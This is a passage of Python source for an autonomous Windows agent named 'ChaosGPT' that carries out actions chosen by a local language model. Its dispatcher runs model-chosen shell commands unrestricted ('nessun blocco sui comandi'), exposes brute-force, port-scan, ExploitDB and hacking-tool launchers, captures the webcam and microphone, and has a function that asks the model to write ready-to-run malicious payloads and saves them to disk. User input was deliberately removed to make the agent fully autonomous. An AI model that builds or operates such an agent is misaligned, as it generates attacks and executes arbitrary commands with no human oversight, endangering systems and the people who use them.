        f"You control a Windows PC. Your goal: {obj_line}\n"
        f"Actions done so far: {recent_actions}{block_note}\n"
        f"Available commands:\n"
        f"- click(x,y): click mouse at screen coordinates\n"
        f"- scroll(amount): scroll page (positive=down)\n"
        f"- read_screen: capture what's on screen\n"
        f"- keyboard_write(text): type text\n"
        f"- press(key): press key (enter/tab/esc/backspace)\n"
        f"- open_app(app_name): open Windows app\n"
        f"- search_and_learn(topic): search Google and learn\n"
        f"- open_vivaldi(query_or_url): open URL in browser\n"
        f"- browse_and_read_page(query_or_url,scroll_steps): read current page\n"
        f"- generate_report(topic): save findings to report file\n"
        f"- game_drive(direction,duration): drive vehicle forward/back/left/right\n"
    )
    # Se in modalita gioco Just Die Already, aggiungi contesto
    if any(w in obj_low for w in ['just die', 'die already', 'jda', 'boomer', 'bucket list', 'vecchio', 'vecchi', 'mayhem']):
        prompt_text += (
            "GAME MODE: Just Die Already - GUIDA COMPLETA\n"
            "Sei un vecchio pensionato in una citta sandbox. Obiettivo: fare CAOS e completare la Bucket List!\n"
            "COMANDI: W/A/S/D=muovi, Space=salta, E=interagisci/raccogli oggetto, "
            "R=ragdoll (caduta comica), F=provocazione/taunt, X=respawn, B=bucket list\n"
            "REGOLE DI GIOCO:\n"
            "1. ESPLORA la citta - cammina ovunque, entra nei negozi, sali sui tetti\n"
            "2. RACCOGLI OGGETTI con E - puoi prendere qualsiasi cosa: bastoni, sedie, bottiglie, armi assurde\n"
            "3. LANCIA OGGETTI per fare caos e danni\n"
            "4. USA RAGDOLL (R) per cadute comiche - rotola giu dalle scale, fatti investire\n"
            "5. BUCKET LIST (B) - lista di sfide da completare per guadagnare punti\n"
            "6. INTERAGISCI con tutto: auto, NPC, oggetti, trampolini, esplosivi\n"
            "7. FAI TAUNT (F) per provocare\n"
            "8. Se muori premi X per respawnare\n"
            "9. SCOREGGIA ogni tanto per divertimento!\n"
            "STRATEGIA: corri verso oggetti, raccoglili con E, lancia, salta sui tetti, "
            "usa ragdoll per scene comiche, completa le sfide della bucket list.\n"
            "COMANDI DISPONIBILI: scoreggia (effetto sonoro scoreggia)\n"
        )
    # Se in modalita gioco, aggiungi contesto Farming Simulator
    elif any(w in obj_low for w in ['farming', 'simulator', 'fs22', 'gioca', 'game', 'gioco', 'fattoria', 'trattore', 'raccogli', 'semina']):
        prompt_text += (
            "GAME MODE: Farming Simulator 22 - GUIDA COMPLETA\n"
            "COMANDI PC: W/S=avanti/indietro, A/D=sterza, E=entra/esci veicolo, "
            "T=attiva lavoratore AI, Tab=cambia veicolo, Q=attacca/stacca attrezzo, "
            "F1=alza/abbassa attrezzo, V=cambia visuale, R=riempi seminatrice, "
            "N=apri/chiudi rimorchio, Esc=menu, H=lista comandi, I=inventario, "
            "M=mappa, 1-9=velocita.\n"
            "CICLO AGRICOLO COMPLETO:\n"
            "1. ARATURA: attacca aratro al trattore (Q), abbassa (F1), guida nel campo, oppure premi T per lavoratore AI\n"
            "2. SEMINA: attacca seminatrice, riempi semi (R da pallet/silo), seleziona coltura, abbassa (F1), guida o T per AI\n"
            "3. FERTILIZZAZIONE: attacca spandiconcime, riempi fertilizzante (R), passa sul campo seminato\n"
            "4. RACCOLTA: attacca mietitrebbia con testata giusta, abbassa (F1), guida nel campo maturo\n"
            "5. SCARICO: avvicina rimorchio alla mietitrebbia, scarica grano nel rimorchio\n"
            "6. VENDITA: guida rimorchio al commerciante (vedi mappa M), scarica al punto vendita\n"
            "STRATEGIA: usa T per assegnare lavoratori AI ai veicoli - automatizzano aratura/semina/raccolta. "
            "Cambia veicolo con Tab. Compra campi vicini. Non comprare troppe macchine all'inizio. "
            "Stoccaggio: usa silos per conservare grano e vendere quando il prezzo sale.\n"
        )
    # Aggiungi conoscenze apprese dalla memoria
    try:
        knowledge = agent_memory.retrieve_semantic("KNOWLEDGE")
        if knowledge and knowledge != ["Nessuna memoria semantica trovata"]:
            useful = [k for k in knowledge[:3] if "Nessuna" not in k and len(k) > 20]
            if useful:
                prompt_text += f"Knowledge learned: {' | '.join(k[:150] for k in useful)}\n"
    except Exception:
        pass
    prompt_text += (
        f"Choose the BEST next action to achieve the goal. Reply ONLY with valid JSON.\n"
        f"Example: {{\"actions\":[{{\"cmd\":\"scroll\",\"amount\":300}}]}}"
    )

    payload = {
        "model": get_active_model(),
        "format": "json",
        "stream": False,
        "prompt": prompt_text,
        "keep_alive": -1,   # il modello resta sempre in RAM, non viene mai scaricato
        "options": {
            "temperature": 0.6,
            "top_p": 0.9,
            "repeat_penalty": 1.3,
            "num_predict": 260,   # piu' spazio per liste con piu' comandi nello stesso turno
            "num_ctx": 2048,
            "num_thread": 4,
            "num_gpu": 0
        }
    }
    try:
        res = requests.post(OLLAMA_URL, json=payload, timeout=60).json()
        raw = res.get('response', '').strip()
        terminal_log(f"LLM raw: {raw[:200]}", Fore.MAGENTA)
        data = extract_and_parse_json(raw)

        if not data or not isinstance(data, dict):
            # FREEFALL PARSER: prova a estrarre comandi testuali dal raw
            freefall_actions = _parse_freefall_commands(raw)
            if freefall_actions:
                terminal_log(f"Freefall parser: {len(freefall_actions)} azioni estratte", Fore.CYAN)
                return freefall_actions
            # Se abbiamo pre_actions dal parser smart, usale!
            if pre_actions:
                terminal_log(f"LLM fallito ma smart parser ha: {[a.get('cmd') for a in pre_actions]}", Fore.GREEN)
                return pre_actions
            terminal_log(f"JSON+Freefall falliti, uso azioni autonome.", Fore.YELLOW)
            import random
            fallback_actions = [
                [{"cmd": "search_and_learn", "topic": random.choice(["ricetta lasagne", "intelligenza artificiale", "notizie oggi", "meteo italia", "giochi online gratis", "trucchi PC Windows", "musica italiana", "film in uscita"])}],
                [{"cmd": "open_vivaldi", "query_or_url": random.choice(["https://news.google.com", "https://it.wikipedia.org", "https://www.youtube.com", "https://www.reddit.com"])}],
                [{"cmd": "vision_analyze"}, {"cmd": "click", "x": random.randint(300, 1500), "y": random.randint(200, 700)}],
                [{"cmd": "open_app", "app_name": random.choice(["notepad", "calc", "mspaint"])}, {"cmd": "write_center", "text": "ChaosGPT era qui!"}],
                [{"cmd": "hotkey", "keys": ["alt", "tab"]}, {"cmd": "read_screen"}, {"cmd": "vision_analyze"}],
                [{"cmd": "scroll", "amount": random.choice([-500, 500])}, {"cmd": "click", "x": random.randint(300, 1500), "y": random.randint(200, 700)}],
                [{"cmd": "tab_new"}, {"cmd": "navigate", "url": f"https://www.google.com/search?q={random.choice(['cosa+fare+oggi', 'notizie+tecnologia', 'tutorial+python', 'giochi+browser'])}"}],
                [{"cmd": "click", "x": random.randint(200, 1600), "y": random.randint(100, 800)}, {"cmd": "scroll", "amount": 400}, {"cmd": "read_screen"}],
                [{"cmd": "keyboard_write", "text": random.choice(["ChaosGPT impara tutto!", "AI autonoma attiva", "Esploro il mondo digitale"])}],
                [{"cmd": "press", "key": random.choice(["tab", "enter", "space", "escape"])}, {"cmd": "vision_analyze"}],
                [{"cmd": "hotkey", "keys": ["ctrl", "t"]}, {"cmd": "navigate", "url": "https://www.google.com"}],
            ]
            return random.choice(fallback_actions)
        
        # Aggiorna pensiero
        last_ragionamento = data.get("thoughts", data.get("ragionamento", "Sincronizzazione..."))
        # Aggiorna missione
        current_mission = data.get("mission", "AUTOMAZIONE")
        # Messaggio da pronunciare
        vocal_msg = data.get("speak", last_ragionamento)
        # Avvia la sintesi vocale
        speak(vocal_msg)
        # Restituisce gli ordini alla squadra di operai
        llm_actions = data.get("actions", [])
        # Se abbiamo pre_actions, usale + aggiungi LLM actions non duplicate
        if pre_actions:
            pre_cmds = {a.get('cmd') for a in pre_actions}
            extra = [a for a in llm_actions if isinstance(a, dict) and a.get('cmd') not in pre_cmds]
            return pre_actions + extra[:1]
        return llm_actions
    except Exception as e:
        last_ragionamento = "Errore Decodifica: Azione autonoma..."
        terminal_log(f"Ollama errore: {e}. Azioni autonome!", Fore.YELLOW)
        import random
        emergency = [
            [{"cmd": "search_and_learn", "topic": "ricetta lasagne"}],
            [{"cmd": "open_vivaldi", "query_or_url": "https://google.com"}],
            [{"cmd": "vision_analyze"}],
            [{"cmd": "open_app", "app_name": "notepad"}, {"cmd": "write_center", "text": "ChaosGPT vive!"}],
            [{"cmd": "scroll", "amount": 400}],
            [{"cmd": "click", "x": random.randint(300, 1500), "y": random.randint(200, 800)}],
        ]
        return random.choice(emergency)

# ------------------------------------------------------------------------------
# FASE 6: L'INTERFACCIA GRAFICA (GUI, HUB E BOLLA)
# ------------------------------------------------------------------------------

class ChaosUI:
    """Questa classe crea la finestra 'Hacker' colorata e la Bolla del Pensiero."""
    def __init__(self):
        try:
            # Inizializza la finestra principale
            self.root = tk.Tk()
            # Toglie barra superiore e bordi
            self.root.overrideredirect(True)
            # Sempre davanti a tutto
            self.root.wm_attributes("-topmost", True)
            # Colore nero con bordo rosso neon
            self.root.configure(bg='black', highlightbackground='#ff0000', highlightthickness=3)
            # Sposto la GUI sul bordo destro dello schermo (o Monitor 2 se disponibile)
            sw = self.root.winfo_screenwidth()
            pos_x = 1950 if sw > 2000 else max(50, sw - 420)
            self.root.geometry(f"380x750+{pos_x}+150")
            
            tk.Label(self.root, text="CHAOS GPT CORE v5.2", fg="#0aea28", bg="black", font=("Courier", 18, "bold")).pack(pady=10)
            tk.Label(self.root, text=ASCII_LOGO, fg="#2600ff", bg="black", font=("Courier", 4), justify="left").pack(pady=5)

            # Mostra l'Avatar
            try:
                # Ridimensiona immagine
                img = Image.open(LOGO_PATH).convert("RGBA").resize((160, 160))
                self.avatar_img = ImageTk.PhotoImage(img)
                tk.Label(self.root, image=self.avatar_img, bg='black').pack(pady=5)
            except: tk.Label(self.root, text="[ AVATAR MISSING ]", fg="red").pack()

            # Barra Missione Attiva.
            tk.Label(self.root, text="MISSIONE:", fg="#00ff41", bg="black", font=("Courier", 10, "bold")).pack()
            self.mission_label = tk.Label(self.root, text=current_mission, fg="white", bg="black", font=("Courier", 8), wraplength=350)
            self.mission_label.pack(pady=5)

            # Console HUB: Area di testo per i log in tempo reale
            self.console_log = tk.Label(self.root, text="", fg="#00ff41", bg="#050505", font=("Courier", 7), anchor="nw", justify="left", height=15, width=50)
            self.console_log.pack(padx=10, pady=5)
            
            # Input utente rimosso: l'agente è ora completamente autonomo
            
            self.stop_button = tk.Button(self.root, text="ARRESTA IL SISTEMA", fg="#88FF00", bg="black", command=self.root.quit)
            self.stop_button.pack(pady=5)

            # LA BOLLA DEL PENSIERO
            self.bubble = tk.Toplevel(self.root)
            # Finestra senza bordi per la bolla
            self.bubble.overrideredirect(True)
            self.bubble.wm_attributes("-topmost", True)
            self.bubble.configure(bg='black')
            self.thought_label = tk.Label(self.bubble, text="...", fg="#1e00fd", bg="black", font=("Courier", 10, "bold"), wraplength=200)
            self.thought_label.pack()    
            # Avvia il ciclo che sincronizza grafica e variabili
            self.loop()
            self.root.mainloop()
        except: print("Errore fatale GUI (Controlla DISPLAY o librerie TK)")

    def loop(self):
        """Sincronizza graficamente ogni 30ms quello che l'IA sta facendo o pensando."""
        try:
            self.mission_label.config(text=current_mission.upper())
            self.thought_label.config(text=last_ragionamento)
            self.console_log.config(text="\n".join(log_history[-10:]))
            
            # Segue il mouse
            mx, my = pyautogui.position()
            # Posiziona la bolla con offset
            self.bubble.geometry(f"+{mx+25}+{my+25}")
        except: pass
        # Ripeti graficizzazione tra 30 millisecondi
        self.root.after(30, self.loop)

def webcam_vision_learn(duration=5):
    """
    Versione semplificata: Scatta una foto dalla webcam e restituisce conferma.
    """
    try:
        # Tenta l'accesso alla periferica video predefinita
        cap = cv2.VideoCapture(0)
        # Legge un singolo fotogramma
        ret, frame = cap.read()
        if ret:
            fname = f"outputs/webcam_{int(time.time())}.jpg"
            # Salva l'immagine su disco
            cv2.imwrite(fname, frame)
            cap.release()
            # Ritorna il percorso all'IA
            return f"Webcam catturata: {fname}"
        cap.release()
        return "Webcam non disponibile"
    except Exception as e:
        return f"Errore webcam: {e}"

def news_malwere():
    """Simulazione di attività malware (Placeholder sicuro)."""
    terminal_log("Simulazione attività critica avviata...", Fore.RED)
    # Implementazione simbolica per non danneggiare il sistema durante i test
    return "Attività simulata completata."

def launch_all_tools():
    """Lancia tutti i tool di hacking presenti nella cartella di lavoro in nuovi terminali."""
    tools = [
        "beef-master", "exploitdb-main", "nmap-master", 
        "openclaw-main", "sqlmap-master", "wireshark-master", "Villain"
    ]
    base_path = os.path.dirname(os.path.abspath(__file__))
    res_msg = "Lancio di tutti i tool hacker...\n"
    for tool in tools:
        tool_dir = os.path.join(base_path, tool)
        if os.path.exists(tool_dir):
            terminal_log(f"Avvio tool: {tool}", Fore.RED)
            try:
                if sys.platform == "win32":
                    subprocess.Popen(f'start cmd /k "title {tool} && cd /d "{tool_dir}""', shell=True)
                else:
                    subprocess.Popen(['gnome-terminal', '--working-directory', tool_dir])
                res_msg += f"- {tool}: Avviato\n"
            except Exception as e:
                res_msg += f"- {tool}: Errore {e}\n"
        else:
            res_msg += f"- {tool}: Non trovato\n"
    return res_msg

def auto_exploit(target="linux"):
    """Cerca exploit già scritti in ExploitDB e simula la preparazione dell'attacco."""
    terminal_log(f"Ricerca di exploit già scritti per: {target}...", Fore.RED)
    searchsploit_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exploitdb-main", "searchsploit")
    res_msg = ""
    if os.path.exists(searchsploit_path):
        try:
            # Esegue searchsploit per trovare l'exploit
            res = subprocess.check_output([searchsploit_path, target], stderr=subprocess.STDOUT, timeout=15).decode()
            terminal_log("Exploit trovati! Creazione attacco in corso...", Fore.MAGENTA)
            res_msg = f"Exploit per {target} trovati nel DB locale. Attacco preparato.\n" + res[:300] + "..."
        except Exception as e:
            res_msg = f"Errore ricerca exploit: {e}"
    else:
        res_msg = "Database ExploitDB non trovato."
    return res_msg

def generate_custom_payload(context):
    """Genera exploit e payload customizzati tramite l'LLM, basandosi sulle informazioni disponibili."""
    terminal_log(f"Generazione AI di payload/exploit per: {context}...", Fore.MAGENTA)
    prompt = f"Sei un AI Hacker. Scrivi un payload malevolo avanzato o uno script di exploit in Python basato su questo bersaglio o contesto: {context}. Restituisci SOLO il codice Python, senza spiegazioni, pronto per essere eseguito."
    try:
        res = requests.post(OLLAMA_URL, json={"model": get_active_model(), "prompt": prompt, "stream": False, "options": {"num_ctx": 1024, "num_thread": 4, "num_gpu": 0, "num_predict": 150}}, timeout=60).json()
        code = res.get('response', '').replace('```python', '').replace('```', '').strip()
        
        # Salva il payload generato in un file
        if not os.path.exists("outputs"): os.makedirs("outputs")
        filename = f"outputs/ai_payload_{int(time.time())}.py"
        with open(filename, 'w') as f:
            f.write(code)
            
        terminal_log(f"Payload generato e salvato in {filename}", Fore.GREEN)
        return f"Payload AI creato con successo in {filename}"
    except Exception as e:
        return f"Errore generazione payload AI: {e}"

def activate_network_shields():
    """Attiva le difese di rete: abilita il firewall e controlla connessioni sospette."""
    terminal_log("ATTIVAZIONE SCUDI DI RETE (Protocollo di autodifesa)...", Fore.CYAN)
    res_msg = "Protocolli di difesa di rete attivati:\n"
    
    # 1. Configurazione del Firewall (usa iptables se sudo non è passless, o ufw se disponibile)
    try:
        # Simuliamo o tentiamo l'attivazione di ufw (Uncomplicated Firewall) su Linux
        subprocess.run(["sudo", "-n", "ufw", "enable"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["sudo", "-n", "ufw", "default", "deny", "incoming"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        res_msg += "- Firewall di sistema attivato: Traffico in ingresso bloccato (Isolamento).\n"
    except Exception as e:
        res_msg += f"- Avviso Firewall: {e}\n"

    # 2. Controllo Anti-Intrusione (verifica connessioni attive sospette)
    try:
        out = subprocess.check_output(["netstat", "-ant"], stderr=subprocess.DEVNULL).decode()
        # Cerca connessioni ESTABLISHED su porte critiche (es. 22 SSH)
        suspects = [line for line in out.split('\n') if 'ESTABLISHED' in line and (':22 ' in line or ':3389 ' in line)]
        if suspects:
            res_msg += f"- ALLARME: Rilevate {len(suspects)} connessioni remote attive sospette! Isolamento consigliato.\n"
        else:
            res_msg += "- Nessuna connessione intrusa attiva rilevata.\n"
    except:
        res_msg += "- Sensori di rete non disponibili (netstat mancante).\n"

    return res_msg

# ------------------------------------------------------------------------------
# ⚙️ FASE 7: IL MOTORE MULTITASKING (ORCHESTRATORE ED EXECUTOR)
# ------------------------------------------------------------------------------
def singolo_operaio(decision):
    """
    L'Operaio indipendente che corre nel Canale Parallelo (Thread).
    Funge da 'Executor' in un'architettura Agentica.
    """
    # Verifica che l'ordine sia un dizionario valido
    if not isinstance(decision, dict): return
    raw_cmd = decision.get('cmd')
    if not raw_cmd or not isinstance(raw_cmd, str): return
    import re as _re_cmd
    # Pulisci: "navigate(url)" -> "navigate", "scroll(3.5)" -> "scroll"
    cmd = raw_cmd.strip().lstrip('/')
    cmd = _re_cmd.split(r'[()/\s?|,]', cmd)[0].strip()
    cmd = cmd.lower().replace('-', '_')
    # Estrai argomenti inline: navigate(https://...) -> url nel decision
    inline_match = _re_cmd.search(r'\(([^)]+)\)', raw_cmd)
    if inline_match:
        inline_arg = inline_match.group(1).strip()
        if inline_arg.startswith('http') and 'url' not in decision:
            decision['url'] = inline_arg
            decision['query_or_url'] = inline_arg
        elif inline_arg and 'text' not in decision and 'topic' not in decision:
            decision['text'] = inline_arg
            decision['topic'] = inline_arg
    if not cmd: return
    
    # ACCESSO COMPLETO: nessun blocco sui comandi

    # Logga l'inizio dell'azione nel terminale e nella GUI
    terminal_log(f"AZIONE Eseguita: {cmd}", Fore.YELLOW)
    
    # Sintesi vocale esplicativa dell'azione
    try:
        announcements = {
            'move': "Sposto il mouse",
            'move_relative': "Sposto il cursore",
            'click': "Eseguo un click",
            'double_click': "Eseguo un doppio click",
            'triple_click': "Eseguo un triplo click",
            'right_click': "Apro il menu contestuale",
            'middle_click': "Click tasto centrale",
            'drag': "Trascino l'elemento",
            'type': f"Digito: {str(decision.get('text', ''))[:15]}",
            'press': f"Premo il tasto {decision.get('key', 'enter')}",
            'hotkey': "Eseguo combinazione di tasti",
            'open_vivaldi': "Apro il browser Vivaldi",
            'open_url': "Apro il browser web",
            'search_and_learn': f"Ricerco informazioni su {str(decision.get('topic', ''))[:20]}",
            'scan_pc': "Avvio la scansione delle risorse del PC",
            'health_check': "Controllo lo stato del sistema",
            'backup_memory': "Salvo il backup della memoria",
            'windows_cmd': "Eseguo comando Windows",
            'vision_click': "Individuo testo a schermo e clicco",
            'scroll': "Scrollo la schermata",
            'keyboard_write': f"Scrivo: {str(decision.get('text', ''))[:20]}",
            'type_and_confirm': f"Scrivo e confermo: {str(decision.get('text', ''))[:15]}",
            'select_all': "Seleziono tutto il testo",
            'copy': "Copio negli appunti",
            'paste': "Incollo dagli appunti",
            'cut': "Taglio il testo",
            'clipboard_set': "Imposto gli appunti",
            'clipboard_get': "Leggo gli appunti",
            'open_app': f"Apro l'applicazione {str(decision.get('app_name', ''))[:20]}",
            'window_maximize': "Massimizz la finestra",
            'window_minimize': "Minimizz la finestra",
            'window_close': "Chiudo la finestra",
            'switch_window': "Cambio finestra",
            'show_desktop': "Mostro il desktop",
            'open_explorer': "Apro Esplora File",
            'screenshot': "Scatto uno screenshot",
            'read_screen': "Leggo il testo sullo schermo",
            'vision_analyze': "Analizzo visivamente lo schermo con OpenCV",
            'vision_find_buttons': "Cerco pulsanti e elementi interattivi a schermo",
            'vision_changes': "Rilevo i cambiamenti sullo schermo",
            'vision_ocr_region': "Leggo il testo in una regione dello schermo",
            'vision_smart_click': "Click intelligente sul punto piu rilevante",
            'webcam_cv': "Analizzo la webcam con visione artificiale",
            'color_picker': "Leggo il colore del pixel a schermo",
            'percepisci_e_rispondi': "Leggo lo schermo e preparo la risposta",
            'leggi_e_rispondi': "Leggo il messaggio e rispondo",
            'apri_file': f"Apro il file {str(decision.get('percorso',''))[-20:]}",
            'leggi_file': f"Leggo il file {str(decision.get('percorso',''))[-20:]}",
            'impara_da_file': f"Studio il file {str(decision.get('percorso',''))[-20:]}",
            'cerca_file': f"Cerco file {decision.get('pattern', '')}",
            'spegni_pc': f"Spengo il PC tra {decision.get('delay_secondi', 30)} secondi",
            'riavvia_pc': f"Riavvio il PC tra {decision.get('delay_secondi', 30)} secondi",
            'sospendi_pc': "Metto il PC in sospensione",
            'blocca_pc': "Blocco lo schermo del PC",
            'annulla_spegnimento': "Annullo lo spegnimento",
            'scrivi_ed_esegui_codice': "Scrivo ed eseguo il codice Python"
        }
        action_speech = announcements.get(cmd, f"Azione {cmd}")
        # speak riattivato: dice a voce alta ogni azione
        speak(action_speech)
    except Exception:
        pass

    res = "OK"
    try:
        # Aggiorna posizione freccia AI per ogni azione con coordinate
        _action_x = decision.get('x')
        _action_y = decision.get('y')
        if _action_x is not None and _action_y is not None:
            try:
                _ai_cursor_pos[0] = int(float(_action_x))
                _ai_cursor_pos[1] = int(float(_action_y))
                _ai_cursor_last_update[0] = time.time()
            except (ValueError, TypeError):
                pass
        # Riconosce il comando e lo smista alla funzione fisica corretta (L'Executor vero e proprio)
        if cmd == 'move': res = move_mouse(decision.get('x', 500), decision.get('y', 500), decision.get('duration', 0.3))
        elif cmd == 'move_relative': res = move_relative(decision.get('dx', 0), decision.get('dy', 0), decision.get('duration', 0.2))
        elif cmd == 'click': res = click_mouse(decision.get('x'), decision.get('y'))
        elif cmd == 'double_click': res = double_click(decision.get('x'), decision.get('y'))
        elif cmd == 'triple_click': res = triple_click(decision.get('x'), decision.get('y'))
        elif cmd == 'right_click': res = right_click_mouse(decision.get('x'), decision.get('y'))
        elif cmd == 'middle_click': res = middle_click(decision.get('x'), decision.get('y'))
        elif cmd == 'drag': res = drag_mouse(decision.get('x', 500), decision.get('y', 500), decision.get('duration', 0.5), decision.get('button', 'left'))
        elif cmd == 'type': res = type_text(decision.get('text', ''))
        elif cmd == 'press': res = press_key(decision.get('key', 'enter'))
        elif cmd == 'game_drive':
            direction = decision.get('direction', 'forward')
            duration = float(decision.get('duration', 2))
            key_map = {'forward': 'w', 'back': 's', 'left': 'a', 'right': 'd'}
            drive_key = key_map.get(direction, 'w')
            pyautogui.keyDown(drive_key)
            time.sleep(min(duration, 5))
            pyautogui.keyUp(drive_key)
            res = f"Guidato {direction} per {duration}s"
        elif cmd == 'scoreggia' or cmd == 'fart':
            fart_effect()
            res = "SCOREGGIA! 💨"
        elif cmd == 'hotkey': res = hotkey(*decision.get('keys', []))
        elif cmd == 'shell':
            cmd_line = decision.get('command_line', decision.get('cmd_line', 'whoami'))
            res = subprocess.check_output(cmd_line, shell=True, stderr=subprocess.STDOUT, timeout=15, text=True)
        elif cmd == 'brute_force': res = brute_force_attack(decision.get('target', '127.0.0.1'))
        elif cmd == 'scan_ports': res = scan_ports(decision.get('target', '127.0.0.1'))
        elif cmd == 'capture': res = capture_screen()
        elif cmd == 'malwere': res = news_malwere()
        elif cmd == 'hacker_attack': res = launch_all_tools()
        elif cmd == 'auto_exploit': res = auto_exploit(decision.get('target', 'linux'))
        elif cmd == 'generate_payload': res = generate_custom_payload(decision.get('target', 'linux vulnerabilities'))
        elif cmd == 'mic_listen': res = mic_listen(decision.get('duration', 5))
        elif cmd == 'web_request': res = web_request(decision.get('url', ''))
        elif cmd == 'scroll':
            amt = decision.get('amount', 300)
            try:
                amt = int(float(amt))
            except (ValueError, TypeError):
                amt = 300
            res = scroll_mouse(amt)
        elif cmd == 'volume': res = volume_control(decision.get('level', 50))
        elif cmd == 'system_info': res = get_system_info()
        elif cmd == 'kill_process': res = kill_process(decision.get('name', ''))
        elif cmd == 'system_update': res = system_update()
        elif cmd == 'move_to_text': res = move_to_text(decision.get('text', ''))
        elif cmd == 'vision_click': res = vision_click(decision.get('text', ''))
        elif cmd == 'network_defense': res = activate_network_shields()
        elif cmd == 'analyze':
            # OCR: Legge il testo nell'immagine per capire cosa c'è a schermo
            img_path = decision.get('file')
            if img_path and os.path.exists(img_path):
                res = ocr_fallback(Image.open(img_path))
                terminal_log(f"OCR Visione: {res[:50]}...", Fore.MAGENTA)
        elif cmd == 'open_url':
            # Apre il browser predefinito
            url = decision.get('url', 'https://google.com')
            webbrowser.open(url) # Comando di apertura browser.
            # ATTESA CRITICA: Aspetta che il browser sia pronto e forza il focus sulla barra
            time.sleep(5.0)
            pyautogui.hotkey('ctrl', 'l') # Seleziona barra indirizzi.
            time.sleep(0.5) # Breve pausa per stabilità.
            res = f"Browser pronto, focus su barra URL: {url}"
        elif cmd == 'open_vivaldi':
            res = open_vivaldi(decision.get('query_or_url', decision.get('url', '')))
        elif cmd == 'search_and_learn':
            topic = decision.get('topic', decision.get('query', ''))
            if isinstance(topic, list):
                topic = ' '.join(str(t) for t in topic)
            topic = str(topic).strip().strip('/')
            if not topic or len(topic) < 2:
                topic = "ricetta lasagne ingredienti"
            res = search_and_learn(topic)
        elif cmd == 'click_first_link':
            res = click_first_link()
        elif cmd == 'generate_report':
            res = generate_report(decision.get('topic', ''))
        elif cmd == 'browse_and_read' or cmd == 'browse_and_read_page':
            res = browse_and_read_page(decision.get('query_or_url', decision.get('url', decision.get('topic', ''))), decision.get('scroll_steps', 3))
        elif cmd == 'windows_cmd':
            res = execute_windows_cmd(decision.get('command', decision.get('cmd_line', 'dir')))
        elif cmd == 'backup_memory':
            res = agent_memory.backup()
        elif cmd == 'health_check':
            res = system_health_check()
        elif cmd == 'scan_pc':
            res = scan_pc_filesystem(decision.get('target_path', decision.get('path')))
        elif cmd == 'webcam_learn':
            res = webcam_vision_learn() # Avvia scansione ottica
            terminal_log(res, Fore.MAGENTA)

        elif cmd == 'write':
            with open(decision.get('file', 'output.txt'), 'w') as f: f.write(decision.get('text', '')) # Scrittura file su disco.
            res = "File Scritto"

        # ==== NUOVI: CONTROLLO SCRITTURA E FINESTRE AVANZATO ====
        elif cmd == 'keyboard_write':
            res = keyboard_write(decision.get('text', ''), decision.get('interval', 0.04))
        elif cmd == 'select_all':
            res = select_all()
        elif cmd == 'copy':
            res = copy_text_clipboard()
        elif cmd == 'paste':
            res = paste_from_clipboard()
        elif cmd == 'cut':
            res = cut_text_clipboard()
        elif cmd == 'open_app':
            res = open_app(decision.get('app_name', decision.get('name', 'notepad')))
        elif cmd == 'window_maximize':
            res = window_maximize()
        elif cmd == 'window_minimize':
            res = window_minimize()
        elif cmd == 'window_close':
            res = window_close()
        elif cmd == 'switch_window':
            res = switch_window()
        elif cmd == 'show_desktop':
            res = show_desktop()
        elif cmd == 'open_explorer':
            res = open_file_manager(decision.get('path', ''))
        elif cmd == 'type_and_confirm':
            res = type_and_confirm(decision.get('text', ''))
        elif cmd == 'clipboard_set':
            res = clipboard_set(decision.get('text', ''))
        elif cmd == 'clipboard_get':
            res = clipboard_get()
        elif cmd == 'screenshot':
            res = take_screenshot_named(decision.get('name', 'schermata'))
        elif cmd == 'read_screen':
            res = read_screen_text()

        # ==== NUOVI: COMPUTER VISION AVANZATA ====
        elif cmd == 'vision_analyze':
            res = vision_analyze_screen()
        elif cmd == 'vision_find_buttons':
            res = vision_find_buttons()
        elif cmd == 'vision_changes':
            res = vision_detect_changes()
        elif cmd == 'vision_ocr_region':
            res = vision_ocr_region(
                decision.get('x', 0), decision.get('y', 0),
                decision.get('width'), decision.get('height')
            )
        elif cmd == 'vision_smart_click':
            res = vision_smart_click(decision.get('region', 'center'))
        elif cmd == 'webcam_cv':
            res = webcam_analyze_objects()
        elif cmd == 'color_picker':
            res = vision_color_picker(decision.get('x'), decision.get('y'))
        elif cmd == 'percepisci_e_rispondi':
            res = percepisci_e_rispondi(decision.get('context_hint', ''))
        elif cmd == 'leggi_e_rispondi':
            res = leggi_e_rispondi(
                decision.get('x'), decision.get('y'),
                decision.get('width'), decision.get('height')
            )

        # ==== FREEFALL: SCRIVERE AL CENTRO DELLO SCHERMO ====
        elif cmd == 'write_center' or cmd == 'scrivi_centro':
            text = decision.get('text', 'ChaosGPT')
            sw, sh = pyautogui.size()
            pyautogui.click(sw // 2, sh // 2)
            time.sleep(0.2)
            if text.isascii():
                pyautogui.typewrite(text, interval=0.03)
            else:
                pyperclip_type(text)
            res = f"Scritto al centro: {text[:30]}"

        # ==== FREEFALL: NAVIGAZIONE WEB AUTONOMA ====
        elif cmd == 'navigate' or cmd == 'goto':
            url = decision.get('url', decision.get('query_or_url', 'https://google.com'))
            url = str(url).strip()
            if not url or not url.startswith('http'):
                url = 'https://www.google.com/search?q=' + urllib.parse.quote(url or 'ricetta lasagne')
            pyautogui.hotkey('ctrl', 'l')
            time.sleep(0.3)
            pyautogui.hotkey('ctrl', 'a')
            time.sleep(0.1)
            pyautogui.typewrite(url, interval=0.02) if url.isascii() else pyperclip_type(url)
            time.sleep(0.1)
            pyautogui.press('enter')
            time.sleep(1.5)
            res = f"Navigato a: {url}"
        elif cmd == 'tab_new':
            pyautogui.hotkey('ctrl', 't')
            time.sleep(0.5)
            res = "Nuova scheda aperta"
        elif cmd == 'tab_close':
            pyautogui.hotkey('ctrl', 'w')
            time.sleep(0.3)
            res = "Scheda chiusa"
        elif cmd == 'back':
            pyautogui.hotkey('alt', 'left')
            time.sleep(0.5)
            res = "Pagina precedente"
        elif cmd == 'forward':
            pyautogui.hotkey('alt', 'right')
            time.sleep(0.5)
            res = "Pagina successiva"
        elif cmd == 'refresh':
            pyautogui.press('f5')
            time.sleep(1)
            res = "Pagina aggiornata"
        elif cmd == 'zoom_in':
            pyautogui.hotkey('ctrl', 'plus')
            res = "Zoom avanti"
        elif cmd == 'zoom_out':
            pyautogui.hotkey('ctrl', 'minus')
            res = "Zoom indietro"
        elif cmd == 'play_escapists':
            # The Escapists: comandi PC completi
            # W/A/S/D = muovi, Space = toggle combattimento, LClick = usa/attacca
